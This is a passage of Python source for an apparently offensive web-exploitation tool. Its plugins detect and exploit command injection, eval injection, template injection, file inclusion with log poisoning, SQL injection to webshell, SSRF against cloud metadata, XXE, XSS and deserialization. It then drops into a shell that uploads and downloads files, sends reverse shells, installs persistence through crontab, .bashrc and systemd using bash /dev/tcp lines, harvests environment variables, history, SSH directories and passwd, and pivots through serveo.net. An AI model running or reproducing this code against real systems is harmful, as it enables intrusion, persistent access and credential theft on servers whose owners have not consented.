                r = self.http.request("GET", finding.endpoint,
                                      headers={finding.param: f"127.0.0.1;{cmd}"})
                return self._strip_html(r.text)
            if finding.vector.startswith("cmd_ping_") and not finding.vector.endswith("_blind"):
                r = self._send(finding.endpoint, finding.param, f"127.0.0.1;{cmd}")
                return self._strip_html(r.text)
        except requests.RequestException as e:
            return f"[err] {e}"
        return ""

# ============================================================================
# PLUGIN: EVAL INJECTION (Python/PHP/Node/Ruby/Java)
# ============================================================================

class EvalPlugin(BasePlugin):
    name = "eval"
    vector = "eval"

    ENDPOINTS = ["/calc", "/eval", "/expr", "/api/calc", "/api/eval"]
    PARAMS = ["expr", "code", "eval", "q", "cmd"]

    @staticmethod
    def _strip_html(body: str) -> str:
        soup = BeautifulSoup(body or "", "html.parser")
        pre = soup.find("pre")
        return pre.get_text().strip() if pre else (body or "").strip()

    def detect(self, target: str) -> List[Finding]:
        findings = []
        base = target.rstrip("/")
        for ep in self.endpoints:
            url = base + ep
            for param in self.params:
                try:
                    r = self._send(url, param, "1+1")
                    if HttpClient.is_blocked(r):
                        continue
                    txt = self._strip_html(r.text)
                    if re.fullmatch(r"\s*2\s*", txt):
                        findings.append(Finding(
                            target=target, endpoint=url,
                            vector="eval_get", param=param,
                            payload="1+1", evidence=txt[:200],
                        ))
                except requests.RequestException:
                    pass
        return findings

    def exploit(self, finding: Finding, cmd: str) -> str:
        for lang, data in Payloads.EVAL.items():
            payload = data["exec"].format(cmd=cmd)
            try:
                r = self._send(finding.endpoint, finding.param, payload)
                txt = self._strip_html(r.text)
                low = txt.lower()
                if txt and "<html" not in low and "<!doctype" not in low:
                    return txt
            except requests.RequestException:
                continue
        return "[exploit failed: no output]"

# ============================================================================
# PLUGIN: SSTI
# ============================================================================

class SSTIPlugin(BasePlugin):
    name = "ssti"
    vector = "ssti"

    ENDPOINTS = ["/hello", "/greet", "/template", "/render", "/page", "/hello"]
    PARAMS = ["name", "q", "search", "template", "page", "view", "s"]

    @staticmethod
    def _strip_html(body: str) -> str:
        soup = BeautifulSoup(body or "", "html.parser")
        pre = soup.find("pre")
        return pre.get_text().strip() if pre else (body or "").strip()

    def detect(self, target: str) -> List[Finding]:
        findings = []
        base = target.rstrip("/")
        for ep in self.endpoints:
            url = base + ep
            for param in self.params:
                for engine, probe in Payloads.SSTI.items():
                    try:
                        r = self._send(url, param, probe["probe"])
                        if HttpClient.is_blocked(r):
                            continue
                        txt = self._strip_html(r.text)
                        if probe["expect"] in txt.split()[:5]:
                            findings.append(Finding(
                                target=target, endpoint=url,
                                vector=f"ssti_{engine}", param=param,
                                payload=probe["probe"], evidence=txt[:200],
                            ))
                            break
                    except requests.RequestException:
                        pass
        return findings

    def exploit(self, finding: Finding, cmd: str) -> str:
        engine = finding.vector.replace("ssti_", "")
        if engine not in Payloads.SSTI:
            return "[unknown ssti engine]"
        payload = Payloads.SSTI[engine]["exec"].format(cmd=cmd)
        try:
            r = self._send(finding.endpoint, finding.param, payload)
            return self._strip_html(r.text)
        except requests.RequestException as e:
            return f"[err] {e}"

# ============================================================================
# PLUGIN: LFI / Path Traversal
# ============================================================================

class LFIPlugin(BasePlugin):
    name = "lfi"
    vector = "lfi"

    ENDPOINTS = ["/read", "/file", "/download", "/view", "/page", "/include"]
    PARAMS = ["file", "path", "page", "view", "include", "filename", "doc", "template"]

    @staticmethod
    def _strip_html(body: str) -> str:
        soup = BeautifulSoup(body or "", "html.parser")
        pre = soup.find("pre")
        return pre.get_text().strip() if pre else (body or "").strip()

    def detect(self, target: str) -> List[Finding]:
        findings = []
        base = target.rstrip("/")
        for ep in self.endpoints:
            url = base + ep
            for param in self.params:
                for payload in Payloads.LFI["linux"]:
                    try:
                        r = self._send(url, param, payload)
                        if HttpClient.is_blocked(r):
                            continue
                        txt = self._strip_html(r.text)
                        if any(m in txt for m in Payloads.LFI["markers"]):
                            findings.append(Finding(
                                target=target, endpoint=url,
                                vector="lfi", param=param,
                                payload=payload, evidence=txt[:300],
                            ))
                            break
                    except requests.RequestException:
                        pass
        return findings

    def exploit(self, finding: Finding, cmd: str) -> str:
        try:
            self.http.request("GET", finding.endpoint, headers={"User-Agent": f"<?php system($_GET['c']); ?> {cmd}"})
        except requests.RequestException:
            pass
        for log in Payloads.LFI["log_poison_locations"]:
            try:
                r = self._send(finding.endpoint, finding.param, log,
                               extra_params={"c": cmd})
                txt = self._strip_html(r.text)
                if txt and "root:" not in txt:
                    return txt
            except requests.RequestException:
                pass
        return "[lfi: log poisoning attempted]"

# ============================================================================
# PLUGIN: SQLi → RCE
# ============================================================================

class SQLiPlugin(BasePlugin):
    name = "sqli"
    vector = "sqli"

    ENDPOINTS = ["/user", "/item", "/search", "/product", "/api/item"]
    PARAMS = ["id", "user", "q", "search", "cat", "page", "item"]

    @staticmethod
    def _strip_html(body: str) -> str:
        soup = BeautifulSoup(body or "", "html.parser")
        pre = soup.find("pre")
        return pre.get_text().strip() if pre else (body or "").strip()

    def detect(self, target: str) -> List[Finding]:
        findings = []
        base = target.rstrip("/")
        for ep in self.endpoints:
            url = base + ep
            for param in self.params:
                for db, data in Payloads.SQLI.items():
                    try:
                        r_true = self._send(url, param, data["probe"])
                        r_false = self._send(url, param, data["probe_false"])
                        if HttpClient.is_blocked(r_true) or HttpClient.is_blocked(r_false):
                            continue
                        t_true = self._strip_html(r_true.text)
                        t_false = self._strip_html(r_false.text)
                        if t_true != t_false and len(t_true) != len(t_false):
                            findings.append(Finding(
                                target=target, endpoint=url,
                                vector=f"sqli_{db}", param=param,
                                payload=data["probe"], evidence=t_true[:300],
                            ))
                            break
                    except requests.RequestException:
                        pass
        return findings

    def exploit(self, finding: Finding, cmd: str) -> str:
        db = finding.vector.replace("sqli_", "")
        data = Payloads.SQLI.get(db, {})
        payload = data.get("rce", "").format(cmd=cmd) or data.get("rce_file", "")
        if not payload:
            return "[sqli: no rce payload]"
        try:
            r = self._send(finding.endpoint, finding.param, payload)
            if db == "mysql":
                # The MySQL payload writes a small webshell; invoke it with cmd.
                parts = urllib.parse.urlsplit(finding.endpoint)
                if parts.scheme and parts.netloc:
                    shell_url = urllib.parse.urlunsplit(
                        (parts.scheme, parts.netloc, "/shell.php", "", "")
                    )
                    try:
                        sh = self.http.request("GET", shell_url, params={"c": cmd})
                        if not HttpClient.is_blocked(sh) and sh.text:
                            txt = self._strip_html(sh.text)
                            if txt:
                                return txt
                    except requests.RequestException:
                        pass
            return self._strip_html(r.text)
        except requests.RequestException as e:
            return f"[err] {e}"

# ============================================================================
# PLUGIN: SSRF (Server-Side Request Forgery)
# ============================================================================

class SSRFPlugin(BasePlugin):
    name = "ssrf"
    vector = "ssrf"

    ENDPOINTS = [
        "/fetch", "/proxy", "/api/fetch", "/api/proxy", "/webhook",
        "/api/preview", "/url", "/load", "/request", "/api/url",
    ]
    PARAMS = ["url", "uri", "path", "dest", "target", "endpoint", "link", "src"]

    # interesting internal targets
    INTERNAL_PROBES = [
        ("http://127.0.0.1/", "loopback"),
        ("http://localhost/", "localhost"),
        ("http://169.254.169.254/latest/meta-data/", "aws_metadata"),
        ("http://metadata.google.internal/computeMetadata/v1/", "gcp_metadata"),
        ("http://[::1]/", "ipv6_loopback"),
        ("file:///etc/passwd", "file_passwd"),
        ("gopher://127.0.0.1:6379/_INFO", "gopher_redis"),
        ("dict://127.0.0.1:11211/stat", "dict_memcached"),
    ]

    @staticmethod
    def _strip_html(body: str) -> str:
        soup = BeautifulSoup(body or "", "html.parser")
        pre = soup.find("pre")
        return pre.get_text().strip() if pre else (body or "").strip()

    def detect(self, target: str) -> List[Finding]:
        findings = []
        base = target.rstrip("/")

        for ep in self.endpoints:
            url = base + ep
            for param in self.params:
                # 1) OOB via CONFIG.oob_host if configured
                if CONFIG.oob_host:
                    marker = f"rcea-{rand_str(6)}"
                    oob_url = f"http://{CONFIG.oob_host}/{marker}"
                    try:
                        r = self._send(url, param, oob_url)
                        if HttpClient.is_blocked(r):
                            continue
                        txt = self._strip_html(r.text)
                        # Only trust an in-band marker that is not a raw URL reflection.
                        if marker in txt and oob_url not in txt:
                            findings.append(Finding(
                                target=target, endpoint=url,
                                vector="ssrf_oob", param=param,
                                payload=oob_url, evidence=txt[:300],
                            ))
                            break
                    except requests.RequestException:
                        pass

                # 2) internal probe (file read / metadata / loopback)
                for probe, label in self.INTERNAL_PROBES:
                    try:
                        r = self._send(url, param, probe)
                        txt = self._strip_html(r.text)
                        low = txt.lower()
                        # SSRF success indicators
                        if label == "file_passwd" and "root:" in txt:
                            findings.append(Finding(
                                target=target, endpoint=url,
                                vector="ssrf_file", param=param,
                                payload=probe, evidence=txt[:300],
                                severity="critical",
                            ))
                            break
                        if label in ("aws_metadata", "gcp_metadata") and (
                            "ami-id" in low or "instance-id" in low
                            or "computemetadata" in low or "project" in low
                        ):
                            findings.append(Finding(
                                target=target, endpoint=url,
                                vector="ssrf_metadata", param=param,
                                payload=probe, evidence=txt[:300],
                                severity="critical",
                            ))
                            break
                        if label == "gopher_redis" and "redis_version" in low:
                            findings.append(Finding(
                                target=target, endpoint=url,
                                vector="ssrf_gopher", param=param,
                                payload=probe, evidence=txt[:300],
                            ))
                            break
                        # loopback / localhost — check diff vs baseline
                        if label in ("loopback", "localhost", "ipv6_loopback") and \
                           r.status_code == 200 and len(txt) > 20 and \
                           "not found" not in low and "error" not in low[:40]:
                            findings.append(Finding(
                                target=target, endpoint=url,
                                vector="ssrf_internal", param=param,
                                payload=probe, evidence=txt[:300],
                            ))
                            break
                    except requests.RequestException:
                        pass

        return findings

    def exploit(self, finding: Finding, cmd: str) -> str:
        # cmd is treated as SSRF URL/payload here (not a shell command)
        try:
            r = self._send(finding.endpoint, finding.param, cmd)
            return self._strip_html(r.text)
        except requests.RequestException as e:
            return f"[err] {e}"


# ============================================================================
# PLUGIN: XXE (XML External Entity)
# ============================================================================

class XXEPlugin(BasePlugin):
    name = "xxe"
    vector = "xxe"

    ENDPOINTS = [
        "/api/xml", "/xml", "/parse", "/api/parse", "/upload/xml",
        "/soap", "/api/soap", "/feed", "/rss", "/api/import",
    ]

    # XML templates
    XML_TEMPLATES = [
        # classic file read
        """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>""",
        # Windows
        """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
<root><data>&xxe;</data></root>""",
        # OOB (blind) — use oob_host if set
        """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://{oob}/xxe.dtd"> %xxe;]>
<root><data>test</data></root>""",
        # parameter entity + error-based (PHP expect)
        """<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]>
<root><data>&xxe;</data></root>""",
    ]

    MARKERS = ["root:", "[fonts]", "uid=", "daemon:", "bin/bash"]

    @staticmethod
    def _strip_html(body: str) -> str:
        soup = BeautifulSoup(body or "", "html.parser")
        pre = soup.find("pre")
        return pre.get_text().strip() if pre else (body or "").strip()

    def detect(self, target: str) -> List[Finding]:
        findings = []
        base = target.rstrip("/")
        method = CONFIG.method if CONFIG.method_explicit else "POST"
        content_type = CONFIG.content_type or "application/xml"
        headers = {"Content-Type": content_type}
        params = dict(CONFIG.extra_fields) if CONFIG.extra_fields else None

        for ep in self.endpoints:
            url = base + ep
            for tpl in self.XML_TEMPLATES:
                payload = tpl.format(oob=CONFIG.oob_host or "127.0.0.1:9")
                try:
                    r = self.http.request(
                        method, url,
                        data=payload.encode("utf-8"),
                        headers=headers,
                        params=params,
                    )
                    if HttpClient.is_blocked(r):
                        continue
                    txt = self._strip_html(r.text)
                    if any(m in txt for m in self.MARKERS):
                        findings.append(Finding(
                            target=target, endpoint=url,
                            vector="xxe_file", param="body",
                            payload=payload[:200], evidence=txt[:300],
                            severity="critical",
                        ))
                        break
                    # OOB marker — with oob_host set, rely on external listener;
                    # here we only check if the response leaks our host.
                    if CONFIG.oob_host and CONFIG.oob_host in txt:
                        findings.append(Finding(
                            target=target, endpoint=url,
                            vector="xxe_oob", param="body",
                            payload=payload[:200], evidence=txt[:300],
                        ))
                        break
                except requests.RequestException:
                    pass

        return findings

    def exploit(self, finding: Finding, cmd: str) -> str:
        # cmd = file path to read, or "oob" for blind XXE
        if cmd.strip().lower() == "oob":
            tpl = self.XML_TEMPLATES[2]
            payload = tpl.format(oob=CONFIG.oob_host or "127.0.0.1:9")
        else:
            payload = (
                '<?xml version="1.0" encoding="UTF-8"?>\n'
                f'<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file://{cmd}">]>\n'
                '<root><data>&xxe;</data></root>'
            )
        method = CONFIG.method if CONFIG.method_explicit else "POST"
        content_type = CONFIG.content_type or "application/xml"
        params = dict(CONFIG.extra_fields) if CONFIG.extra_fields else None
        try:
            r = self.http.request(
                method, finding.endpoint,
                data=payload.encode("utf-8"),
                headers={"Content-Type": content_type},
                params=params,
            )
            return self._strip_html(r.text)
        except requests.RequestException as e:
            return f"[err] {e}"


# ============================================================================
# PLUGIN: XSS (Reflected)
# ============================================================================

class XSSPlugin(BasePlugin):
    name = "xss"
    vector = "xss"

    ENDPOINTS = [
        "/", "/search", "/q", "/hello", "/greet", "/profile",
        "/api/search", "/comment", "/feedback", "/contact",
    ]
    PARAMS = ["q", "search", "name", "query", "s", "input", "message", "comment", "email"]

    # payload → marker expected to appear raw (unescaped)
    PAYLOADS = [
        ("<script>alert(1)</script>", "<script>alert(1)</script>"),
        ('"><svg onload=alert(1)>', '"><svg onload=alert(1)>'),
        ("<img src=x onerror=alert(1)>", "<img src=x onerror=alert(1)>"),
        ("javascript:alert(1)", "javascript:alert(1)"),
        ("'><details open ontoggle=alert(1)>", "'><details open ontoggle=alert(1)>"),
    ]

    @staticmethod
    def _strip_html(body: str) -> str:
        # For XSS do NOT parse HTML — we need the raw response body.
        return body or ""

    def detect(self, target: str) -> List[Finding]:
        findings = []
        base = target.rstrip("/")

        for ep in self.endpoints:
            url = base + ep
            for param in self.params:
                for payload, marker in self.PAYLOADS:
                    try:
                        r = self._send(url, param, payload)
                        if HttpClient.is_blocked(r):
                            continue
                        raw = r.text or ""
                        # Check raw reflection
                        if marker in raw:
                            findings.append(Finding(
                                target=target, endpoint=url,
                                vector="xss_reflected", param=param,
                                payload=payload, evidence=raw[:300],
                                severity="high",
                            ))
                            break
                    except requests.RequestException:
                        pass

        # 2) Check POST form reflection when method was not explicitly set
        # (or when wordlist/endpoint restriction applies with default method).
        if not CONFIG.method_explicit:
            post_endpoints = (
                self.endpoints if self._restricted
                else ["/", "/comment", "/feedback", "/contact"]
            )
            for ep in post_endpoints:
                url = base + ep
                for param in self.params:
                    try:
                        payload = "<script>alert(1)</script>"
                        r = self._send(url, param, payload, method="POST")
                        if HttpClient.is_blocked(r):
                            continue
                        if payload in (r.text or ""):
                            findings.append(Finding(
                                target=target, endpoint=url,
                                vector="xss_post_reflected", param=param,
                                payload=payload,
                                evidence=(r.text or "")[:300],
                            ))
                    except requests.RequestException:
                        pass

        return findings

    def exploit(self, finding: Finding, cmd: str) -> str:
        # cmd is the XSS payload to reflect (not a shell command)
        try:
            method = "POST" if finding.vector.startswith("xss_post") else None
            r = self._send(finding.endpoint, finding.param, cmd, method=method)
            raw = r.text or ""
            # Mark whether the payload is reflected raw or escaped
            if cmd in raw:
                return f"[reflected RAW] {cmd}\n---\n{raw}"
            if cmd.replace("<", "&lt;") in raw:
                return f"[reflected ESCAPED] {cmd}\n---\n{raw}"
            return raw
        except requests.RequestException as e:
            return f"[err] {e}"
      
# ============================================================================
# PLUGIN: DESERIALIZATION
# ============================================================================

class DeserPlugin(BasePlugin):
    name = "deser"
    vector = "deser"
    PARAMS = ["data", "obj", "payload", "session", "token", "state"]

    def detect(self, target: str) -> List[Finding]:
        findings = []
        method = CONFIG.method if CONFIG.method_explicit else "POST"
        # Send serialized markers in common params
        for param in self.params:
            for lang, data in Payloads.DESER.items():
                try:
                    r = self._send(target, param, data["marker"], method=method)
                    if HttpClient.is_blocked(r):
                        continue
                    body = r.text or ""
                    if data["detect"] in body or r.status_code == 500:
                        findings.append(Finding(
                            target=target, endpoint=target,
                            vector=f"deser_{lang}", param=param,
                            payload=data["marker"], evidence=body[:300],
                        ))
                except requests.RequestException:
                    pass
        return findings

    def exploit(self, finding: Finding, cmd: str) -> str:
        return "[deser exploit: needs gadget chain — plug your own payload]"


# ============================================================================
# AUTO-EXPLOIT CHAIN
# ============================================================================

class ExploitChain:
    def __init__(self, http: HttpClient, verifier: Verifier):
        self.http = http
        self.verifier = verifier

    def chain_lfi_to_rce(self, target: str, param: str, cmd: str) -> str:
        """LFI → log poisoning → RCE."""
        # poison User-Agent with PHP code
        try:
            self.http.request("GET", target, headers={
                "User-Agent": f"<?php system($_GET['c']); ?>"
            })
        except requests.RequestException:
            pass
        for log in Payloads.LFI["log_poison_locations"]:
            try:
                r = self.http.request("GET", target, params={param: log, "c": cmd})
                if r.text and "root:" not in r.text and len(r.text) > 10:
                    return r.text
            except requests.RequestException:
                pass
        return "[chain: failed]"

    def chain_sqli_to_rce(self, target: str, param: str, db: str, cmd: str) -> str:
        if db in Payloads.SQLI and "rce" in Payloads.SQLI[db]:
            payload = Payloads.SQLI[db]["rce"].format(cmd=cmd)
            try:
                r = self.http.request("GET", target, params={param: payload})
                return r.text or ""
            except requests.RequestException as e:
                return f"[err] {e}"
        return "[chain: no sqli rce]"


# ============================================================================
# SHELL
# ============================================================================

class Shell:
    def __init__(self, plugin: BasePlugin, finding: Finding):
        self.plugin = plugin
        self.finding = finding
        self.listener = None

    def start_listener(self, port: int):
        """Start a TCP reverse shell listener."""
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind(("0.0.0.0", port))
        s.listen(1)
        console.print(f"[green][+] Listener on 0.0.0.0:{port} — waiting...[/green]")
        conn, addr = s.accept()
        console.print(f"[green][+] Connection from {addr}[/green]")
        self.listener = (conn, addr)
        while True:
            try:
                data = conn.recv(4096)
                if not data:
                    break
                sys.stdout.write(data.decode("utf-8", errors="replace"))
                sys.stdout.flush()
            except KeyboardInterrupt:
                break
        conn.close()
        s.close()

    def run(self):
        console.print(Panel.fit(
            f"[bold green]RCEA Shell — {self.finding.vector}[/bold green]\n"
            f"[yellow]Endpoint:[/yellow] {self.finding.endpoint}\n"
            f"[yellow]Param   :[/yellow] {self.finding.param}\n"
            f"[dim]Commands: exit | quit | recheck | upload <local> <remote> | "
            f"download <remote> <local> | revshell <host> <port> | persistence | "
            f"harvest | pivot <port>[/dim]",
            border_style="green"
        ))
        while not STOP_EVENT.is_set():
            try:
                cmd = Prompt.ask("[bold red]RCEA-Shell#[/bold red]").strip()
                if not cmd:
                    continue
                if cmd.lower() in ("exit", "quit"):
                    break
                if cmd.lower() == "recheck":
                    alive, why = is_alive(self.finding.endpoint)
                    console.print(f"[{'green' if alive else 'red'}]recheck: {alive} ({why})[/]")
                    continue
                if cmd.lower().startswith("upload "):
                    parts = cmd.split()
                    if len(parts) == 3:
                        self._upload(parts[1], parts[2])
                    continue
                if cmd.lower().startswith("download "):
                    parts = cmd.split()
                    if len(parts) == 3:
                        self._download(parts[1], parts[2])
                    continue
                if cmd.lower().startswith("revshell "):
                    parts = cmd.split()
                    if len(parts) == 3:
                        self._revshell(parts[1], int(parts[2]))
                    continue
                if cmd.lower() == "persistence":
                    self._persistence()
                    continue
                if cmd.lower() == "harvest":
                    self._harvest()
                    continue
                if cmd.lower().startswith("pivot "):
                    parts = cmd.split()
                    if len(parts) == 2:
                        self._pivot(int(parts[1]))
                    continue

                out = self.plugin.exploit(self.finding, cmd)
                safe_print(out)
            except KeyboardInterrupt:
                break
            except Exception as e:
                console.print(f"[red][shell error] {e}[/red]")

    def _upload(self, local: str, remote: str):
        if not os.path.isfile(local):
            console.print(f"[red][!] Local file not found: {local}[/red]")
            return
        data = base64.b64encode(open(local, "rb").read()).decode()
        cmd = f"echo {data}|base64 -d>{remote}"
        out = self.plugin.exploit(self.finding, cmd)
        console.print(f"[green][+] Upload {local} -> {remote}[/green]")
        safe_print(out)

    def _download(self, remote: str, local: str):
        out = self.plugin.exploit(self.finding, f"base64 {remote}")
        try:
            raw = base64.b64decode(out.strip().splitlines()[-1])
            open(local, "wb").write(raw)
            console.print(f"[green][+] Download {remote} -> {local} ({len(raw)} bytes)[/green]")
        except Exception as e:
            console.print(f"[red][!] Download failed: {e}[/red]")

    def _revshell(self, host: str, port: int):
        for name, tpl in Payloads.REVERSE_SHELL.items():
            payload = tpl.format(host=host, port=port)
            console.print(f"[yellow]Sending {name} reverse shell...[/yellow]")
            out = self.plugin.exploit(self.finding, payload)
            if out:
                console.print(f"[green][+] {name} sent[/green]")
                break

    def _persistence(self):
        cmds = [
            "crontab -l 2>/dev/null; echo '* * * * * bash -i >& /dev/tcp/127.0.0.1/4444 0>&1' | crontab -",
            "echo 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1' >> ~/.bashrc",
            "mkdir -p ~/.config/systemd/user && cat > ~/.config/systemd/user/pwn.service <<EOF\n[Service]\nExecStart=/bin/bash -c 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1'\n[Install]\nWantedBy=default.target\nEOF\nsystemctl --user enable pwn",
        ]
        for c in cmds:
            out = self.plugin.exploit(self.finding, c)
            if out:
                safe_print(out)
                break

    def _harvest(self):
        cmds = [
            "env",
            "cat ~/.bash_history 2>/dev/null",
            "cat /etc/passwd",
            "ls -la /home/*/.ssh 2>/dev/null",
            "cat /proc/self/environ 2>/dev/null | tr '\\0' '\\n'",
        ]
        for c in cmds:
            console.print(f"[yellow]$ {c}[/yellow]")
            out = self.plugin.exploit(self.finding, c)
            safe_print(out)

    def _pivot(self, port: int):
        cmd = f"ssh -R {port}:localhost:22 serveo.net 2>/dev/null || socat TCP-LISTEN:{port},fork TCP:127.0.0.1:22"
        out = self.plugin.exploit(self.finding, cmd)
        safe_print(out)


# ============================================================================
# PLUGIN REGISTRY
# ============================================================================

PLUGINS: List[type] = [
    CmdInjectionPlugin,
    EvalPlugin,
    SSTIPlugin,
    LFIPlugin,
    SQLiPlugin,
    DeserPlugin,
    SSRFPlugin,
    XXEPlugin,
    XSSPlugin,
]


# ============================================================================
# TARGET SCANNER
# ============================================================================

def is_alive(base_url: str, timeout: Optional[float] = None) -> Tuple[bool, str]:
    timeout = timeout or CONFIG.timeout
    http = HttpClient()
    try:
        r = http.request("GET", base_url, timeout=timeout, allow_redirects=True)
        block = HttpClient.is_blocked(r)
        if block:
            return True, f"alive but blocked: {block}"
        return True, f"HTTP {r.status_code}"
    except requests.exceptions.SSLError as e:
        return False, f"SSL error: {e}"
    except requests.exceptions.ConnectionError as e:
        return False, f"Connection refused/unreachable: {e}"
    except requests.exceptions.Timeout:
        return False, f"Timeout after {timeout}s"
    except requests.RequestException as e:
        return False, f"Request error: {e}"


def scan_target(target: str, plugin_names: Optional[List[str]] = None,
                param: str = "host", wordlist: Optional[str] = None,
                _queue_id: Optional[int] = None) -> List[Finding]:
    http = HttpClient()
    verifier = Verifier(http)

    if not is_alive(target)[0]:
        console.print(f"[red][!] Target not alive: {target}[/red]")
        return []

    console.print(f"[green][+] Target alive: {target}[/green]")

    forced = getattr(CONFIG, "plugin", None)
    if forced:
        plugin_names = [forced]

    endpoints = load_endpoint_wordlist(wordlist or CONFIG.wordlist)
    qid = _queue_id
    if STATE_DB and qid is None:
        qid = STATE_DB.add_queue(target, "", param, ",".join(plugin_names or []))

    plugins_to_run = []
    for P in PLUGINS:
        if plugin_names and P.name not in plugin_names:
            continue
        plugins_to_run.append(P(http, verifier, endpoints=endpoints))

    all_findings: List[Finding] = []

    with Progress(
        SpinnerColumn(),
        TextColumn("[progress.description]{task.description}"),
        BarColumn(),
        transient=True,
    ) as prog:
        task = prog.add_task(f"[yellow]Scanning {target}...", total=len(plugins_to_run))
        for plugin in plugins_to_run:
            try:
                if param and param != "host":
                    if endpoints:
                        # Keep wordlist endpoints while restricting to --param.
                        plugin.params = [param]
                        findings = plugin.detect(target)
                    elif hasattr(plugin, "detect_url"):
                        findings = plugin.detect_url(target, param)
                    else:
                        plugin.params = [param]
                        findings = plugin.detect(target)
                else:
                    findings = plugin.detect(target)
                for f in findings:
                    all_findings.append(f)
                    REPORTER.add(f)
                    if STATE_DB:
                        STATE_DB.add_finding(f)
            except Exception as e:
                LOG.log("ERROR", f"plugin {plugin.name}: {e}")
            prog.update(task, advance=1)

    if qid:
        STATE_DB.mark_done(qid)
    return all_findings


def scan_multi(targets: List[str], plugin_names: Optional[List[str]] = None):
    with ThreadPoolExecutor(max_workers=max(1, CONFIG.threads)) as ex:
        futs = {ex.submit(scan_target, t, plugin_names): t for t in targets}
        for fut in as_completed(futs):
            t = futs[fut]
            try:
                findings = fut.result()
                console.print(f"[cyan][=] {t}: {len(findings)} finding(s)[/cyan]")
            except Exception as e:
                console.print(f"[red][!] {t}: {e}[/red]")


# ============================================================================
# INTERACTIVE MODE
# ============================================================================


def run_target_flow(url: str, endpoint: Optional[str] = None,
                    param: str = "host", wordlist: Optional[str] = None,
                    plugin: Optional[str] = None,
                    plugins: Optional[List[str]] = None):
    """Single-target flow: alive check → scan → shell."""
    alive, reason = is_alive(url)
    if not alive:
        console.print(Panel.fit(
            f"[bold red]Target not alive[/bold red]\n"
            f"[yellow]URL   :[/yellow] {url}\n"
            f"[yellow]Reason:[/yellow] {reason}",
            border_style="red"
        ))
        return False

    if "blocked" in reason.lower():
        console.print(Panel.fit(
            f"[bold yellow]⚠ Target alive but WAF/CF blocked[/bold yellow]\n"
            f"[yellow]URL   :[/yellow] {url}\n"
            f"[yellow]Reason:[/yellow] {reason}\n"
            f"[dim]Tips: use --evasion stealth, --cookie cf_clearance=..., "
            f"or --proxy-file.[/dim]",
            border_style="yellow"
        ))
        # Continue scanning anyway (plugin-level block detection filters bad responses)
    else:
        console.print(f"[green][+] Target alive: {url} ({reason})[/green]")

    # Forward plugin selection, param, and endpoint to scan
    plugin_names = [plugin] if plugin else plugins

    if endpoint:
        # Endpoint override: scan this exact URL directly without plugin ENDPOINTS loops
        full_url = url.rstrip("/") + "/" + endpoint.lstrip("/")
        console.print(f"[green][+] Endpoint override: {full_url}[/green]")
        findings = scan_single_endpoint(full_url, param, plugin_names)
    else:
        findings = scan_target(url, plugin_names=plugin_names, param=param, wordlist=wordlist)

    if not findings:
        console.print("[yellow][!] No findings.[/yellow]")
        return True

    REPORTER.print_table()

    # Pick first finding
    f = findings[0]
    # Map vector prefix → plugin
    prefix_map = {
        "cmd_ping": CmdInjectionPlugin,
        "eval": EvalPlugin,
        "ssti": SSTIPlugin,
        "lfi": LFIPlugin,
        "sqli": SQLiPlugin,
        "deser": DeserPlugin,
        "ssrf": SSRFPlugin,
        "xxe": XXEPlugin,
        "xss": XSSPlugin,
    }
    plugin_cls = None
    for prefix, cls in prefix_map.items():
        if f.vector.startswith(prefix):
            plugin_cls = cls
            break
    if not plugin_cls:
        console.print(f"[red][!] No plugin matching vector: {f.vector}[/red]")
        return True
    http = HttpClient()
    verifier = Verifier(http)
    plugin_inst = plugin_cls(http, verifier)
    Shell(plugin_inst, f).run()
    return True

def scan_single_endpoint(url: str, param: str,
                         plugin_names: Optional[List[str]] = None,
                         _queue_id: Optional[int] = None) -> List[Finding]:
    """Scan a single specific endpoint — without looping over plugin ENDPOINTS."""
    http = HttpClient()
    verifier = Verifier(http)
    findings: List[Finding] = []

    forced = getattr(CONFIG, "plugin", None)
    if forced:
        plugin_names = [forced]

    qid = _queue_id
    if STATE_DB and qid is None:
        qid = STATE_DB.add_queue(url, url, param, ",".join(plugin_names or []))

    plugins_to_run = []
    for P in PLUGINS:
        if plugin_names and P.name not in plugin_names:
            continue
        plugins_to_run.append(P(http, verifier))

    with Progress(
        SpinnerColumn(),
        TextColumn("[progress.description]{task.description}"),
        transient=True,
    ) as prog:
        task = prog.add_task(f"[yellow]Scanning {url}...", total=len(plugins_to_run))
        for plugin in plugins_to_run:
            try:
                # Force plugin to scan this exact URL, not its own ENDPOINTS
                fs = plugin.detect_url(url, param)
                for f in fs:
                    findings.append(f)
                    REPORTER.add(f)
                    if STATE_DB:
                        STATE_DB.add_finding(f)
            except Exception as e:
                LOG.log("ERROR", f"plugin {plugin.name}: {e}")
            prog.update(task, advance=1)

    if qid:
        STATE_DB.mark_done(qid)
    return findings

def interactive_mode(plugin_names: Optional[List[str]] = None):
    console.print(Panel.fit(
        "[bold cyan]MODE INTERACTIVE[/bold cyan]\n"
        "[yellow]Enter target URL. 'exit'/'quit' to leave.[/yellow]\n"
        "[yellow]Type 'help' for full command reference.[/yellow]\n"
        "[dim]Example: https://lab.local  or  http://127.0.0.1:5000[/dim]",
        border_style="cyan"
    ))

    while True:
        try:
            url = Prompt.ask("[bold green]Target URL[/bold green]").strip()
            if not url:
                continue
            if url.lower() in ("exit", "quit"):
                break
            if url.lower() in ("help", "?", "menu"):
                print_help()
                continue

            wl_input = Prompt.ask(
                "[bold cyan]Endpoint wordlist file (empty = default)[/bold cyan]",
                default=CONFIG.wordlist or ""
            ).strip()
            wl = wl_input if wl_input and os.path.isfile(wl_input) else None

            p = Prompt.ask("[bold cyan]Parameter GET[/bold cyan]", default="host").strip() or "host"

            run_target_flow(url, param=p, wordlist=wl, plugins=plugin_names)
        except KeyboardInterrupt:
            console.print("\n[yellow]Interactive mode stopped.[/yellow]")
            break


# ============================================================================
# CLI
# ============================================================================

def positive_int(value: str) -> int:
    try:
        ivalue = int(value)
    except ValueError:
